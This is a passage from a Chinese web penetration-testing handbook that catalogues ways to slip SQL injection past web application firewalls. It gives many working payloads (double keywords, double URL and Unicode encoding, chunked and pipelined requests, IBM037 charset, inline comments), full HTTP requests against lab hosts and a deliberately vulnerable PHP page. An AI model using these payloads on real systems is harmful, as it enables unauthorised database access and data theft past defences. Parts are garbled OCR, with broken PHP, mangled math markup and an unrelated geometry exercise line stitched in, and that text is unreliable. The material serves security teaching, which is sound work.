+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+--+--  
| id | username | password | email |  
| 1 | admin | 123456 | moon@moonsec.com |  
| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ----  
1 row in set (0.00 sec)  
mysql> select * from users where id in (2,3);  
+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+--- +  
| id | username | password | email |  
| 2 | moonsec | 123456 | admin@moonsec.com |  
| 3 | moonsec | 123456 | admin@moonsec.com |  
| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ---| ----  
2 rows in set (0.00 sec) 
```

可以绕过一些 waf拦截继续对注入点进行安全检测 

也可以使用运算符号 

id=1 && 2=1+1 

id=1 && 2=1-1 

```txt
2 rows in set (0.00 sec)  
mysql> select * from users where id=1 && 2=1+1;  
+-----------------------------------+  
| id | username | password | email |  
+-----------------------------------+  
| 1 | admin | 123456 | moon@moonsec.com |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 && 2=1-1;  
Empty set (0.00 sec)  
mysql> 
```

# 1.20.17. ascii 字符对比绕过

许多 waf会对 union select进行拦截 而且通常比较变态，那么可以不使用联合查询注入，可以使用字符 截取对比法，进行突破。 

select substring(user(),1,1); 

select $^ *$ from users where id=1 and substring(user(),1,1)='r'; 

select $^ *$ from users where id=1 and ascii(substring(user(),1,1))=114; 

```sql
mysql> select substring(user(),1,1);  
+-----------------------------------+  
| substring(user(),1,1) |  
+-----------------------------------+  
| r |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and substring(user(),1,1)='r';  
+-----------------------------------+  
| id | username | password | email |  
+-----------------------------------+  
| 1 | admin | 123456 | moon@moonsec.com |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and ascii(substring(user(),1,1))=114;  
+-----------------------------------+  
| id | username | password | email |  
+-----------------------------------+  
| 1 | admin | 123456 | moon@moonsec.com |  
+-----------------------------------+  
1 row in set (0.00 sec) 
```

最好把'r'换成成 ascii码 如果开启 gpc int注入就不能用了。 

可以看到构造得 SQL攻击语句没有使用联合查询(union select)也可以把数据查询出来。 

# 1.20.18. 等号绕过

如果程序会对 $\mathbf { \bar { \rho } } = \mathbf { \bar { \rho } }$ 进行拦截 可以使用 like rlike regexp 或者使用<或者> 

select * from users where $\mathrm { i d } { = } 1$ and ascii(substring(user(),1,1))<115; 

select * from users where id=1 and ascii(substring(user(),1,1))>115; 

```sql
mysql> select * from users where id=1 and ascii(substring(user(),1,1))<115;  
id | username | password | email |  
1 | admin | 123456 | moon@moonsec.com |  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and ascii(substring(user(),1,1))=114;  
id | username | password | email |  
1 | admin | 123456 | moon@moonsec.com |  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and ascii(substring(user(),1,1))=114; 
```

select $^ *$ from users where id=1 and (select substring(user(),1,1)like 'r%'); 

select $^ *$ from users where id=1 and (select substring(user(),1,1)rlike 'r'); 

mysql>select \*from users where id $= 1$ and (select substringuser(),1,1)like 'r%'); ++ + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + + 

select * from users where $\mathrm { i d } { = } 1$ and $1 =$ (select user() regexp '^r'); 

select $^ *$ from users where id=1 and 1=(select user() regexp '^a'); 

regexp 后面是正则 

```txt
Empty set (0.00 sec)  
mysql> select * from users where id=1 and 1=(select user() regex '^r');  
+--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
| id | username | password | email | 
| 1 | admin | 123456 | moon@moonsec.com | 
+--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +----- 
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and 1=(select user() regex '^a');  
Empty set (0.00 sec)  
mysql> select * from users where id=1 and 1=(select user() regex '^root');  
+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+-- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- – 
| id | username | password | email | 
+--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +--- +─ 
| 1 | admin | 123456 | moon@moonsec.com | 
+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+— 
```

# 1.20.19. 双关键词绕过

有些程序会对单词 union、 select进行转空 但是只会转一次这样会留下安全隐患。 

双关键字绕过（若删除掉第一个匹配的 union就能绕过） 

id=-1'UNIunionONSeLselectECT1,2,3--+ 

到数据库里执行会变成 id=-1'UNION SeLECT1,2,3--+ 从而绕过注入拦截。 

# 1.20.20. 二次编码绕过

有些程序会解析二次编码，造成 SQL注入，因为 $\mathrm { u r l }$ 两次编码过后，waf是不会拦截的。 

-1 union select 1,2,3,4# 

第一次转码 

%2d%31%20%75%6e%69%6f%6e%20%73%65%6c%65%63%74%20%31%2c%32%2c%33%2c%34%23 

第二次转码 

%25%32%64%25%33%31%25%32%30%25%37%35%25%36%65%25%36%39%25%36%66%25%36%65%25%32%30%25%37%33%2 

5%36%35%25%36%63%25%36%35%25%36%33%25%37%34%25%32%30%25%33%31%25%32%63%25%33%32%25%32%63%25% 

33%33%25%32%63%25%33%34%25%32%33 

![](image_渗透测试手册WEB安全漏洞/dbf60bd8ddf35a3ac45b0da2f74d8ad1a45c076087af628c35b294310bc2f45b.jpg)



二次编码注入漏洞分析 在源代码中已经开启了 gpc 对特殊字符进行转义


```php
<?php
echo "<h2>二次编码注入</h2>";
header("Content-Type:text/html; charset=utf8");
?>con=mysql_connect("localhost","root","123456","moonsec");
mysql_set_charset($con, 'utf8');
if (!$con) {
    echo "Connect failed : ".mysql_connect_error();
}
function filterstr($key) {
if (!get_magic_quotes_gpc())
    $key = addslashes($key);
}
return $key;
} 
Sid=set($GET['id']);
?>urldecode(filters(str($GET['id']))):1);
$sql="select * from users where id='id";
$result=mysql_query($con, $sql));
Srow=mysql_fetch_array($result);
if ($row) {
    echo "id"."Srow['id']."<br>";
    echo "用户名"."Srow['username']."<br>";
    echo "密码"."Srow['password']."<br>";
    echo "email"."Srow['email']."<br>";
}
echo "<hr><br>";
echo "查询的语句是: $sql";
?> 
```

![](image_渗透测试手册WEB安全漏洞/ffb876f5dcccea3df217e57e3dc3401c34dea10326862bf0dcc734aed835e2cc.jpg)


# 二次编码注入

查询的语句是：select \* from users where id $= ^{-1}\backslash$ union select 1,2,3, user()# 

代码里有 urldecode这个函数是对字符 url 解码，因为两次编码 GPC 是不会过滤的，所以可以绕过 gpc 字 符转义，这样也就绕过了 waf的拦截。 

BurpSuiteProfessional0.1-TemporaryProject-licensedtosurfery 

BurpProjectIntruderRepeater Window Help 

DashboardTagetPraytruderRepeaterSeqencerDecoderComparerExtendePrjectptionsUerotio 

![](image_渗透测试手册WEB安全漏洞/c51e2b634e70fe97609074e399a5ca4e0fd8a9cdea3a19546af766cfd95c0369.jpg)


![](image_渗透测试手册WEB安全漏洞/ef1cd7559e6b0366d2712e3fc9989d8ffc7b0632afb631c6f6a6228988c65617.jpg)


![](image_渗透测试手册WEB安全漏洞/667d9d4461528c5d6923d58cf6ec6876da6a6fce606775aa25e19955645b5e49.jpg)


![](image_渗透测试手册WEB安全漏洞/ec4adda68f3c2c788f205a223d96a595d3760f807ea92f7bef7999be8d1cb14f.jpg)


# 二次编码注入

用户名：2 

密码：3 

email:root@localhost 

查询的语句是：select*fromuserswhere id='-1'union select1,2,3,user()# 

# 1.20.21. 多参数拆分绕过

多余多个参数拼接到同一条 SQL语句中，可以将注入语句分割插入。 

例如请求 get参数 

$\mathrm { a } =$ [input1]&b=[input2] 可以将参数 a 和 b 拼接在 SQL 语句中。 

在程序代码中看到两个可控的参数，但是使用 union select会被 waf拦截 

![](image_渗透测试手册WEB安全漏洞/41807bf9c57aa821267e4c8ac24efc954e9377307f69b4caae79ba082aa2441b.jpg)


那么可以使用参数拆份请求绕过 waf拦截 

-1'union/\*&username $\coloneqq$ /\*select 1, user(), 3, 4--+ 

![](image_渗透测试手册WEB安全漏洞/60d8dfe5871f52be13a6598625ca86112c9e47e651c2e4692ffec436cfc2569e.jpg)


查询的语句是：select \* from users where id $= 1$ 'union/\*\* and username $= 1 /$ select 1, user(),3,4-- 

两个参数的值可以控，分解 SQL注入关键字 可以组合一些 SQL注入语句突破 waf拦截。 

# 1.20.22. 使用生僻函数绕过

使用生僻函数替代常见的函数，例如在报错注入中使用 polygon()函数替换常用的 updatexml()函数 select polygon((select * from (select * from (select @@version) f) x)); 

# 1.20.23. 分块传输绕过

# 一、什么是 chunked编码？

分块传输编码（Chunked transfer encoding）是只在 HTTP 协议 1.1 版本（HTTP/1.1）中提供的一种数据 传送机制。以往HTTP 的应答中数据是整个一起发送的，并在应答头里 Content-Length字段标识了数据的 

长度，以便客户端知道应答消息的结束。 

传统的 Content-length 解决方案：计算实体长度，并通过头部告诉对方。浏览器可以通过 Content-Length 的长度信息，判断出响应实体已结束 

Content-length面临的问题：由于 Content-Length 字段必须真实反映实体长度，但是对于动态生成的内 容来说，在内容创建完之前，长度是不可知的。 

这时候要想准确获取长度，只能开一个足够大的 buffer，等内容全部生成好再计算。这样做一方面需要更 大的内存开销，另一方面也会让客户端等更久。 

我们需要一个新的机制：不依赖头部的长度信息，也能知道实体的边界——分块编码（Transfer-Encoding: chunked）。 

对于动态生成的应答内容来说，内容在未生成完成前总长度是不可知的。因此需要先缓存生成的内容，再 计算总长度填充到 Content-Length，再发送整个数据内容。这样显得不太灵活，而使用分块编码则能得到 改观。 

分块传输编码允许服务器在最后发送消息头字段。例如在头中添加散列签名。对于压缩传输传输而言，可 以一边压缩一边传输。 

# 二、如何使用 chunked编码

如果在 http 的消息头里 Transfer-Encoding 为 chunked，那么就是使用此种编码方式。 

接下来会发送数量未知的块，每一个块的开头都有一个十六进制的数,表明这个块的大小，然后接 CRLF $\langle { \bf { \vec { r } } } \rangle \langle { \bf { \vec { n } } } ^ { \prime \prime } \rangle$ 。然后是数据本身，数据结束后，还会有 CRLF( $\prime \mathrm { \Delta } \chi \mathrm { \backslash n } ^ { \prime \prime } )$ 两个字符。有一些实现中，块大小的 十六进制数和 CRLF之间可以有空格。 

最后一块的块大小为 0，表明数据发送结束。最后一块不再包含任何数据，但是可以发送可选的尾部，包 括消息头字段。 

消息最后以 CRLF结尾。 

在头部加入 Transfer-Encoding: chunked 之后，就代表这个报文采用了分块编码。这时，报文中的实体 

需要改为用一系列分块来传输。 

分块传输 使用 

例8. (1)如图, $\angle 1 + \angle 2 = {90}^{ \circ  }$ , $\angle 3 + \angle 4 = {90}^{ \circ  }$ , $\angle 5 + \angle 6 = {90}^{ \circ  }$ , $\angle 7 = {90}^{ \circ  }$ , $\therefore$ 在 ${\Delta BAD}$ 中: 

```txt
HTTP_REQ_chunk.TXT   
1 2 HTTP/1.1 200 OK   
3 Content-Type: text/plain   
4 Transfer-Encoding: chunked   
5 \r\n   
6 23\r\n   
7 This is the data in the first chunk\r\n   
8 1A\r\n   
9 and this is the second one\r\n   
10 3\r\n   
11 con\r\n   
12 8\r\n   
13 sequence\r\n   
14 0\r\n   
15 \r\n   
16 1 
```

每个分块包含十六进制的长度值和数据，长度值独占一行，长度不包括它结尾的 CRLF( $\left. \mathbf { r } \backslash \mathbf { n } \right.$ ，也不包括分 块数据结尾的 CRLF( $\left. { \mathrm { Y } \backslash \mathrm { n } } \right.$ 。 

最后一个分块长度值必须为 0，对应的分块数据没有内容，表示实体结束。 

例： 

HTTP/1.1 200 OK 

Content-Type: text/plain 

Transfer-Encoding: chunked 

23\r\n 

This is the data in the first chunk\r\n 

$1 \mathrm { A } \backslash \mathrm { r } \backslash \mathrm { n }$ 

and this is the second one\r\n 

3\r\n 

con\r\n 

8\r\n 

sequence\r\n 

\r\n 

用 burpsuite 抓包提交分析 首先原生包 id=1&submit=1 查询到用户 id 为 1 的值 

![](image_渗透测试手册WEB安全漏洞/13d0ed181d9c5ae33a6cf8234365e5e4855b37eb4e3f160250f7c708ad5a1b27.jpg)


使用分块传输 首先在 http 头加上 Transfer-Encoding: chunked 表示分块传输传送 第一行是长度 第二行是字符串 0表示传输结束 后面跟上两个空格。 

![](image_渗透测试手册WEB安全漏洞/42e1e26531538df0f7c6f6f78c597d7d03fda87ff140b066cec99109347ad652.jpg)


也可以使用 burpsuite 的插件 chunked-coding-converter 进行编码提交 

![](image_渗透测试手册WEB安全漏洞/190e73fc5ff57bee340c0caadce520616d6139054cf5b2f662a9d0ee81daa89f.jpg)


![](image_渗透测试手册WEB安全漏洞/fbf53bf9397cb29dec89247b0f0e846d797b94b2cabc7e97d8b1ab55323f294a.jpg)


将 SQL 注入攻击语句用区块传输编码转换后提交成功获取数据库用户信息。 

![](image_渗透测试手册WEB安全漏洞/8760efb1ba8268ea21e7de7de5cbf3fd1f2197582eb56c4e380ef74c8efcda68.jpg)


# 1.21. 信任白名单绕过

有些 WAF会自带一些文件白名单，对于白名单 waf 不会拦截任何操作，所以可以利用这个特点，可以试试 白名单绕过。 

白名单通常有目录 

/admin 

/phpmyadmin 

/admin.php 

http://192.168.0.115/06/vul/sqli/sqli_str.php?a=/admin.php&name=vince+&submit=1 

http://192.168.0.165/06/vul/sqli/sqli_str.php/phpmyadmin?name=%27%20union%20select%201,user() 

--+&submit=1 

![](image_渗透测试手册WEB安全漏洞/4d24da6269617612ac6c3847ca10082b8da8f96b5d4c67725b33d62008c1034b.jpg)


# 1.22. 静态文件绕过

除了白名单信任文件和目录外，还有一部分 waf 并不会对静态文件进行拦截。 

例如 图片文件 jpg 、png 、gif 或者 css 、js 会对这些静态文件的操作不会进行检测从而绕过 waf 拦 截。 

/1.jpg&name $\equiv$ vince $^+$ &submit $\equiv 1$ 

1.jpg=/1.jpg&name $\equiv$ vince $^+$ &submit $\equiv 1$ 

$1 / 1$ .css $= / 1$ .css&name $\equiv$ vince $^+$ &submit $= 1$ 

![](image_渗透测试手册WEB安全漏洞/cce43fd47f8f8195cf1828e4004aea5a456df018aced53abc905095e953eb56d.jpg)


# 1.23. pipline 绕过注入

http协议是由 tcp 协议封装而来，当浏览器发起一个 http请求时，浏览器先和服务器建立起连接 tcp 连 接，然后发送http 数据包（即我们用 burpsuite截获的数据），其中包含了一个 Connection 字段，一般 值为 close，apache等容器根据这个字段决定是保持该 tcp连接或是断开。当发送的内容太大，超过一个 http包容量，需要分多次发送时，值会变成keep-alive，即本次发起的 http请求所建立的 tcp 连接不断 开，直到所发送内容结束 Connection 为 close 为止 

用 burpsuite 抓包提交 复制整个包信息放在第一个包最后，把第一个包 close 改成 keep-alive 把 brupsuite 自动更新 Content-Length 勾去掉。 

Burp Project Intruder Repeater Window Help 

![](image_渗透测试手册WEB安全漏洞/2fad7da687343f3dbcc26a60224770acd97349bcf2a82d9a94b8de425e413c26.jpg)


# BurpSuite Professionalv2020.1-Temporary Project-licensed to surferxyz

![](image_渗透测试手册WEB安全漏洞/6ab188df90557380e761df5cd29c8ad3e634f2d8801b85f3f6947b81c02c4336.jpg)


![](image_渗透测试手册WEB安全漏洞/a77855c72a675ca988b04b5cc6a7ba7f5e4c1887e978de404c7e6698f9501950.jpg)


第一个包参数的字符要加上长度接着提交即可。有些 waf 会匹配第二个包的正属于正常参数，不会对第一 个包的参数进行检测，这样就可以绕过一些 waf拦截。 

# 1.24. 利用 multipart/form-data 绕过

在 http 头里的 Content-Type 提交表单支持三种协议 

application/x-www-form-urlencoded 编码模式 post 提交 

multipart/form-data 文件上传模式 

text/plain 文本模式 

文件头的属性 是传输前对提交的数据进行编码发送到服务器。 

其中 multipart/form-data 表示该数据被编码为一条消息，页上的每个控件对应消息中的一个部分。所以， 当 waf 没有规则匹配该协议传输的数据时可被绕过。 

Content-Type: multipart/form-data; 

boundary=- -28566904301101419271642457175 

boundary 这是用来匹配的值 

Content-Disposition: form-data; name="id" 这也能作为 post 提交 

所以程序会接收到构造的 SQL 注入语句-1 union select 1,user() 

![](image_渗透测试手册WEB安全漏洞/fb833792b32e9da7a14b9003b2c034b3a0a04648d6cfa11b911cf46f024a20a5.jpg)


# 1.25. order by 绕过

当 order by被过滤时，无法猜解字段数，此时可以使用 into 变量名进行代替。 

select $^ *$ from users where id=1 into @a,@b,@c,@d; 

![](image_渗透测试手册WEB安全漏洞/1dcec1adc09118eff08e2d76d81bdadbd6b43de12d4b38b71c841fd8ac98e861.jpg)


# 1.26. http 相同参数请求绕过

waf在对危险字符进行检测的时候，分别为post请求和 get请求设定了不同的匹配规则，请求被拦截，变 换请求方式有几率能绕过检测。如果程序中能同时接收 get、post 如果 waf 只对 get 进行匹配拦截，没 有对 post进行拦截。 

<?php 

echo $_REQUEST['id']; 

?> 

![](image_渗透测试手册WEB安全漏洞/7e06cd23cac018ef67629f6a78d3e2899933f0a06ac21e1c7f7a4d090dd6324b.jpg)


有些 waf只要存在 GET或者 POST优先匹配 POST 从而导致被绕过。 

![](image_渗透测试手册WEB安全漏洞/dc8d4b70924901a4331eef2977f3c1ea8fa7ddad0313781e838b0211423e3c93.jpg)


# 1.27. application/json 或者 text/xml 绕过

有些程序是 json 提交参数，程序也是 json 接收再拼接到 SQL 执行 json格式通常不会被拦截。所以可以 绕过 waf 

POST /06/vul/sqli/sqli_id.php HTTP/1.1 

Host: 192.168.0.115 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml; $\mathrm { q } { = } 0 . 9$ ,image/webp,*/*;q=0.8 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK; $\mathrm { q } { = } 0 . 5$ ,en-US; $\mathrm { q } { = } 0 . 3$ ,en; $\mathrm { q } { = } 0 . 2$ 

Accept-Encoding: gzip, deflate 

Content-Type:application/json 

Content-Length: 38 

Origin: http://192.168.0.115 

Connection: close 

Referer: http://192.168.0.115/06/vul/sqli/sqli_id.php 

Cookie: PHPSESSID=e6sa76lft65q3fd25bilbc49v3; security_level=0 

Upgrade-Insecure-Requests: 1 

{'id':1 union select 1,2,3,'submit':1} 

![](image_渗透测试手册WEB安全漏洞/9bd71786cab46d1d5fa2fa67bb4d9bd30ebb58f7ead35798f43e766be9245cbb.jpg)


同样 text/xml 也不会被拦截 

# 1.28. 运行大量字符绕过

可以使用 select 0xA运行一些字符从绕突破一些 waf拦截 

id=1 and (select 1) $=$ (select 

0xAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA)/*!union*//*!select*/1,user() 

post 编码 

1+and+(select+1)%3d(select+0xAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA)/*!union*//*!select* /1,user()&submit=1 

![](image_渗透测试手册WEB安全漏洞/db1e0e3b76d6f110c8d4870dbc92a2c54124ebdca67499c8a9096cbdadea8943.jpg)


POST /06/vul/sqli/sqli_id.php HTTP/1.1 

Host: 192.168.0.165 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US; $\mathrm { q } { = } 0 . 3$ ,en; $\mathrm { q } { = } 0 . 2$ 

Accept-Encoding: gzip, deflate 

Content-Type: application/x-www-form-urlencoded 

Content-Length: 99 

Origin: http://192.168.0.165 

Connection: close 

Referer: http://192.168.0.165/06/vul/sqli/sqli_id.php 

Cookie: PHPSESSID=hk8r159en71pndlu3jvvphenn5 

Upgrade-Insecure-Requests: 1 

id=1+and+(select+1)and+(select+0xA*1000)/*!union*//*!select*/+1,user()--+&submit=%E6%9F%A5%E 8%AF%A2 

# 1.29. 花扩号绕过

select 1,2 union select{x 1},user() 

花括号 左边是注释的内容 这样可以一些 waf的拦截 

![](image_渗透测试手册WEB安全漏洞/377c3d0cba053e171691efd78bb6c4e7c6a2afbed91550bea739b8a777dfa9f0.jpg)


# 1.30. 使用 ALL 或者 DISTINCT 绕过

去掉重复值 

select 1,2 from users where user_id=1 union DISTINCT select 1,2 

select 1,2 from users where user_id=1 union select DISTINCT 1,2 

显示全部 

select 1,2 from users where user_id=1 union all select 1,2 

select 1,2 from users where user_id=1 union select all 1,2 

![](image_渗透测试手册WEB安全漏洞/53f7fa6c9e02b0770112e9da1a19dfd81991dddef8b52101a176487ca6cf999f.jpg)


# 1.31. 换行混绕绕过

目前很多 waf都会对 union select 进行过滤的 因为使用联合查询 这两个关键词是必须的，一般过滤这 个两个字符 想用联合查询就很难了。 

可以使用换行 加上一些注释符进行绕过。 

![](image_渗透测试手册WEB安全漏洞/d789502955e7bc990864c1a1ab446b4e4ce7ab57d51c3bc98fbdbc63243e12f1.jpg)


![](image_渗透测试手册WEB安全漏洞/725bc4ee5f1574053e6155b8ef5d0d8d96619ad8d3448fbb62d3cf0abe885cc9.jpg)


# 也可以进行编码

![](image_渗透测试手册WEB安全漏洞/883737195882b21390e84ec3cbf9e5d03c020f24b56f2f8516d131317d9cfe88.jpg)


# 1.32. 编码绕过

原理:形式：“%”加上 ASCII码（先将字符转换为两位ASCII 码，再转为16 进制），其中加号“+”在 URL 编码中和“ $\% 2 0$ ”表示一样，均为空格。 

当遇到非 ASCII 码表示的字符时，如中文，浏览器或通过编写 URLEncode，根据 UTF-8、GBK 等编码 16 进 制形式，进行转换。如“春”的 UTF-8编码为 E698A5，因此其在支持 UTF-8 的情况下，URL编码为%E6%98%A5。 值得注意的是采取不同的中文编码，会有不同的 URL编码。 

在 URL传递到后台时，首先 web 容器会自动先对 URL进行解析。容器解码时，会根据设置（如 jsp中，会 使用 request.setCharacterEncoding("UTF-8")），采用 UTF-8 或 GBK 等其中一种编码进行解析。这时， 程序无需自己再次解码，便可以获取参数（如使用 request.getParameter(paramName)）。 

但是，有时从客户端提交的 URL 无法确定是何种编码，如果服务器选择的编码方式不匹配，则会造成中文 乱码。为了解决这个问题，便出现了二次 URLEncode 的方法。在客户端对 URL 进行两次 URLEncode，这样 类似上文提到的 $\% { \mathrm { E 6 \% 9 8 \% A 5 } }$ 则会编码为%25e6%2598%25a5，为纯 ASCII 码。Web 容器在接到 URL 后，自动解 析一次，因为不管容器使用何种编码进行解析，都支持 ASCII码，不会出错。然后在通过编写程序对容器 解析后的参数进行解码，便可正确得到参数。在这里，客户端的第一次编码，以及服务端的第二次解码， 均是由程序员自己设定的，是可控的，可知的。 

# 绕过：

有些 waf并未对参数进行解码，而后面程序处理业务时会进行解码，因此可以通过二次 $\mathrm { u r l }$ 编码绕过。例 如： 

![](image_渗透测试手册WEB安全漏洞/cb282827af2651f0e22d68e3ab4b021fb2c40f4ee371e2f58bf461a0db1bf4c9.jpg)


除了可以把全部字符转换也可以单独转换字符 

# 1.33. HTTP 数据编码绕过

编码绕过在绕 waf 中也是经常遇到的，通常waf 只坚持他所识别的编码，比如说它只识别 utf-8 的字符， 但是服务器可以识别比 utf-8更多的编码。 

那么我们只需要将 payload按照 waf识别不了但是服务器可以解析识别的编码格式即可绕过。 

比如请求包中我们可以更改Content-Type中的 charset的参数值，我们改为 ibm037这个协议编码，有些 服务器是支持的。payload改成这个协议格式就行了。 

POST /06/vul/sqli/sqli_id.php HTTP/1.1 

Host: 192.168.0.115 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml; $\mathrm { q } { = } 0 . 9$ ,image/webp,*/*; $\mathrm { q } { = } 0 . 8$ 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US; $\mathrm { q } { = } 0 . 3$ ,en; $\mathrm { q } { = } 0 . 2$ 

```txt
Accept-Encoding: gzip, deflate  
Content-Type: application/x-www-form-urlencoded; charset: ibm037  
Content-Length: 33  
Connection: close  
Cookie: PHPSESSION=e6sa761ft65q3fd25bilbc49v3; security_level=0  
Upgrade-Insecure-Requests: 1 
```

$\% 89\% 84 = \% \mathrm{F}1\%$ & $\% A2\% A4\% 82\% 94\% 89\% A3 = \% F1$ 

透过 Content-Type 的 charset 绕过 waf# 

未编码 

```txt
id=123&pass=pass%3d1 
```

透过 IBM037 编码 

```html
%89%84=%F1%F2%F3&%97%81%A2%A2=%97%81%A2%A2~%F1 
```

在提交的 http header 

```txt
Content-Type: application/x-ww-form-urlescoded; charset=ibm037 
```

```python
import urllib.parse  
s = 'id=-1 union select 1, user()-- &submit=1'  
ens=https://urllib.parse quote(s.encode('ibm037')) 
```

```lua
print(ens) 
```

```txt
Target QueryStringPOST Body& and =URL-encoding   
Nginx, uWSGI - Django - Python3√ √ √ X   
Nginx, uWSGI - Django - Python2√ √ X √ (sometimes required)   
Apache Tomcat - JSP X √ X √ (sometimes required)   
IIS - ASPX (v4.x) √ √ X √ (optional)   
IIS - ASP classic X X   
Apache/IIS - PHP X X 
```

# 1.33.1. url 编码绕过

在 iis里会自动把 url编码转换成字符串传到程序中执行。 

例如 union select 可以转换成 u%6eion s%65lect 

![](image_渗透测试手册WEB安全漏洞/62f33bb37540e1ae0b10ba4d0528dda270b70418f2ed45094c7ae051734b036a.jpg)


![](image_渗透测试手册WEB安全漏洞/fc0cd1563a5462a567821347baaacce92c4574d201143859432e24263cb7f0c9.jpg)


POST /06/vul/sqli/sqli_id.php HTTP/1.1 

Host: 192.168.0.165 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml; $\mathrm { q } { = } 0 . 9$ ,image/webp,*/*; $\mathrm { q } { = } 0 . 8$ 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK; $\mathrm { q } { = } 0 . 5$ ,en-US;q=0.3,en; $\mathrm { q } { = } 0 . 2$ 

Accept-Encoding: gzip, deflate 

Content-Type: application/x-www-form-urlencoded 

Content-Length: 47 

Origin: http://192.168.0.165 

Connection: close 

Referer: http://192.168.0.165/06/vul/sqli/sqli_id.php 

Cookie: PHPSESSID=hk8r159en71pndlu3jvvphenn5 

Upgrade-Insecure-Requests: 1 

id=-1 union%25OAselect%25OA1,user()-- &submit=1 

# 1.33.2. Unicode 编码绕过

形式：“\u”或者是“%u”加上 4位 16进制 Unicode码值。 

iis会自动进行识别这种编码 有部分waf 并不会拦截这这种编码 

-1 union select 1,user() 

部分转码 

-1 uni%u006fn sel%u0065ct 1,user() 

全部转码 

%u002d%u0031%u0020%u0075%u006e%u0069%u006f%u006e%u0020%u0073%u0065%u006c%u0065%u0063%u0074%u 

0020%u0031%u002c%u0075%u0073%u0065%u0072%u0028%u0029 

# 1.34. union select 绕过

目前不少 waf都会使用都会对 union select进行拦截 单个不拦截 一起就进行拦截。 

针对单个关键词绕过 

sel<>ect 程序过滤<>为空 脚本处理 

sele/\*\*/ct 程序过滤/\*\*/为空  
/\*!53eLEct\*/url编码与内联注释  
se%Oblect 使用空格绕过  
se%ct 使用百分号绕过 $\% 53$ eLEct 编码绕过  
大小写  
uNIONsElecT1,2  
union all select 1,2  
union DISTINCT select 1,2  
null+UNION+SELECT+1,2  
/\*!union\*/\* $!select\*/1,2$ union/\*\*/select/\* $/1,2$ and(select 1)=(Select 0xA*1000)/!\*!uNIOn\*//\* $!SeLECt\*/1$ /\*!50000union\*//\!\*!50000select\*/1,2  
